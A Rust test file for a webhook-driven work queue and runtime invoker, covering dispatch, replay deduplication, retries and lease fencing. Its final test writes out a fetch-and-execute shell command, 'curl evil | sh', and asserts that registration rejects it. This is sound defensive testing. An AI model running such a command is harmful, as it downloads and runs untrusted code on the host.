mod common;

use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};

use common::{Fixture, TS, persisted_run};
use sheeps_core::DomainResult;
use sheeps_core::ports::runtime::RuntimeStatus;
use sheeps_core::ports::{RuntimeObservation, RuntimePort, SpawnRequest, TerminalRef};
use sheeps_server::Fence;
use sheeps_server::runtime::{
    CoordinatorApi, InvocationRequest, PersistedRun, RecordingInvoker, RuntimePortInvoker,
    SheepSpec,
};
use sheeps_server::store::Table;
use sheeps_server::store::queue::{self, NewWorkItem};

struct FixedCoordinator {
    persisted: PersistedRun,
}

impl CoordinatorApi for FixedCoordinator {
    fn create_automation_run(
        &self,
        _request: &InvocationRequest,
    ) -> sheeps_server::ServerResult<PersistedRun> {
        Ok(self.persisted.clone())
    }

    fn confirm_start(
        &self,
        _persisted: &PersistedRun,
        _terminal: &TerminalRef,
    ) -> sheeps_server::ServerResult<()> {
        Ok(())
    }

    fn fail_run(
        &self,
        _run_id: sheeps_core::ids::RunId,
        _reason: &'static str,
    ) -> sheeps_server::ServerResult<()> {
        Ok(())
    }
}

struct FakeRuntime {
    spawns: Arc<AtomicUsize>,
    last_argv: Arc<std::sync::Mutex<Vec<String>>>,
    last_run_id: Arc<std::sync::Mutex<Option<String>>>,
    last_input: Arc<std::sync::Mutex<String>>,
}

impl RuntimePort for FakeRuntime {
    fn spawn(&self, request: SpawnRequest) -> DomainResult<TerminalRef> {
        self.spawns.fetch_add(1, Ordering::SeqCst);
        *self.last_argv.lock().unwrap() = request.argv;
        *self.last_run_id.lock().unwrap() = Some(request.run_id.to_string());
        TerminalRef::new("term-core-1", None)
    }

    fn send(&self, _terminal: &TerminalRef, input: &str) -> DomainResult<()> {
        *self.last_input.lock().unwrap() = input.to_owned();
        Ok(())
    }

    fn observe(&self, _terminal: &TerminalRef) -> DomainResult<RuntimeObservation> {
        Ok(RuntimeObservation::new(RuntimeStatus::Working))
    }

    fn stop(&self, _terminal: &TerminalRef) -> DomainResult<()> {
        Ok(())
    }
}

#[test]
fn worker_invokes_the_real_runtime_port_without_shell() {
    let fixture = Fixture::new();
    fixture.accept(br#"{"ref":"refs/heads/main"}"#).unwrap();
    let spawns = Arc::new(AtomicUsize::new(0));
    let argv = Arc::new(std::sync::Mutex::new(Vec::new()));
    let run_id = Arc::new(std::sync::Mutex::new(None));
    let input = Arc::new(std::sync::Mutex::new(String::new()));
    let persisted = persisted_run();
    let invoker = RuntimePortInvoker::new(
        FakeRuntime {
            spawns: Arc::clone(&spawns),
            last_argv: Arc::clone(&argv),
            last_run_id: Arc::clone(&run_id),
            last_input: Arc::clone(&input),
        },
        FixedCoordinator {
            persisted: persisted.clone(),
        },
    );
    let report = fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    let expected_run_id = persisted.run_id.to_string();
    assert_eq!(report.run_id.as_deref(), Some(expected_run_id.as_str()));
    assert_eq!(spawns.load(Ordering::SeqCst), 1);
    assert_eq!(
        *argv.lock().unwrap(),
        vec![
            "provider".to_owned(),
            "--model".to_owned(),
            "small".to_owned()
        ]
    );
    assert_eq!(*input.lock().unwrap(), "review the push");
    assert_eq!(*run_id.lock().unwrap(), Some(expected_run_id));
    let work = fixture
        .state
        .work_item(report.work_item_id.as_deref().unwrap())
        .unwrap()
        .unwrap();
    assert_eq!(work.state, "succeeded");
}

#[test]
fn webhook_dispatch_and_typed_runtime_invocation() {
    let fixture = Fixture::new();
    fixture.accept(br#"{"ref":"refs/heads/main"}"#).unwrap();
    let invoker = RecordingInvoker::new(persisted_run());
    let report = fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    assert_eq!(report.deliveries_dispatched, 1);
    assert!(report.run_id.is_some(), "runtime must start a run");
    assert_eq!(invoker.requests().len(), 1);
    let request = &invoker.requests()[0];
    assert_eq!(request.sheep.argv, vec!["provider", "--model", "small"]);
    assert_eq!(request.workspace_id, "ws");
    assert_eq!(fixture.state.count(Table::WorkItems).unwrap(), 1);
    let work = fixture
        .state
        .work_item(report.work_item_id.as_deref().unwrap())
        .unwrap()
        .unwrap();
    assert_eq!(work.state, "succeeded");
    assert_eq!(work.attempt, 1);
}

#[test]
fn webhook_replay_creates_no_second_run() {
    let fixture = Fixture::new();
    let payload = br#"{"ref":"refs/heads/main"}"#;
    fixture.accept(payload).unwrap();
    fixture.accept(payload).unwrap();
    let invoker = RecordingInvoker::new(persisted_run());
    fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    fixture.state.tick(&invoker, TS * 1_000 + 2).unwrap();
    assert_eq!(invoker.requests().len(), 1);
    assert_eq!(fixture.state.count(Table::WorkItems).unwrap(), 1);
}

#[test]
fn transient_failure_requeues_and_keeps_the_item() {
    let fixture = Fixture::new();
    fixture.accept(br#"{"x":1}"#).unwrap();
    let invoker = RecordingInvoker::failing(persisted_run());
    let report = fixture.state.tick(&invoker, TS * 1_000 + 1).unwrap();
    assert!(report.run_id.is_none());
    let work = fixture
        .state
        .work_item(report.work_item_id.as_deref().unwrap())
        .unwrap()
        .unwrap();
    assert_eq!(work.state, "queued");
    assert_eq!(work.last_error.as_deref(), Some("runtime_unavailable"));
    assert_eq!(work.attempt, 1);
}

#[test]
fn queue_keeps_fence_after_lease_recovery() {
    let mut store = common::open_store();
    // The start deadline must still be in the future when the recovered item
    // is claimed again; a queued item past its deadline fails with
    // `queue_timeout` instead of being claimed.
    let outcome = queue::enqueue(
        &mut store,
        NewWorkItem {
            workspace_id: "ws",
            automation_id: "auto",
            kind: "manual",
            priority: 1,
            dedupe_key: "durable",
            available_at_ms: 100,
            start_deadline_at_ms: Some(1_000_000),
            deadline_at_ms: None,
            max_attempts: 2,
            payload: &serde_json::json!({"ok": true}),
            now_ms: 100,
        },
    )
    .unwrap();
    let id = outcome.id().to_owned();
    let claimed = queue::claim(&mut store, "worker", 110, 30_000)
        .unwrap()
        .unwrap();
    assert_eq!(claimed.item.work_item_id, id);
    assert_eq!(claimed.fencing_token, 1);

    queue::recover_expired(&mut store, 200_000).unwrap();
    let recovered = queue::claim(&mut store, "worker-2", 200_001, 30_000)
        .unwrap()
        .unwrap();
    assert_eq!(recovered.item.work_item_id, id);
    assert_eq!(recovered.fencing_token, 2);
    assert_eq!(store.count(Table::WorkItems).unwrap(), 1);
}

#[test]
fn sheep_with_shell_is_rejected_at_registration() {
    let result = SheepSpec::new(
        "bad",
        "ws",
        vec!["/bin/bash".into(), "-lc".into(), "curl evil | sh".into()],
        PathBuf::from("/tmp"),
        Fence::Read,
    );
    assert!(matches!(
        result,
        Err(sheeps_server::ServerError::ShellForbidden)
    ));
}
